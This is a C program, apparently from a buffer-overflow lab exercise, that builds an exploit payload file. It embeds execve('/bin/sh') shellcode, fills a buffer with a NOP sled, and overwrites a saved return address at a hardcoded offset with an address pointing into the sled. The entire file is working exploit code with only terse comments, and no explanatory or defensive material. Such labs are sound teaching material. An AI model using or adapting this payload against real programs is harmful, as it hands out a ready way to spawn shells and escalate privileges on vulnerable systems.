#include <stdlib.h>
#include <stdio.h>
#include <string.h>

/* 32-bit x86 shellcode: execve("/bin/sh", 0, 0) */
const char shellcode[] = \
"\x31\xc0"         /* xorl    %eax,%eax     */
"\x50"             /* pushl   %eax          */
"\x68""//sh"       /* pushl   $0x68732f2f   */
"\x68""/bin"       /* pushl   $0x6e69622f   */
"\x89\xe3"         /* movl    %esp,%ebx     */
"\x50"             /* pushl   %eax          */
"\x53"             /* pushl   %ebx          */
"\x89\xe1"         /* movl    %esp,%ecx     */
"\x99"             /* cdql                   */
"\xb0\x0b"         /* movb    $0x0b,%al     */
"\xcd\x80"         /* int     $0x80         */
;

int main(int argc, char ** argv) {
    char buffer[1024];
    FILE *badfile;

    /* 1. Fill with NOP sled (0x90) */
    memset(&buffer, 0x90, 1024);

    /* 2. Put shellcode at offset 300 */
    memcpy(buffer + 300, shellcode, sizeof(shellcode));

    /* 3. Overwrite saved return address at offset 94
     *    (distance from buffer to saved EIP = 94, measured in GDB)
     *    buffer address = 0xffffccbe (measured in the console)
     *    Jump into the NOP sled at buffer + 200 */
    int *ptr = (int *)(buffer + 94);
    *ptr = 0xffffccbe + 200;

    badfile = fopen("badfile", "w+");
    fwrite(buffer, 512, 1, badfile);
    fclose(badfile);

    printf("Completed writing\n");
    return 0;
}
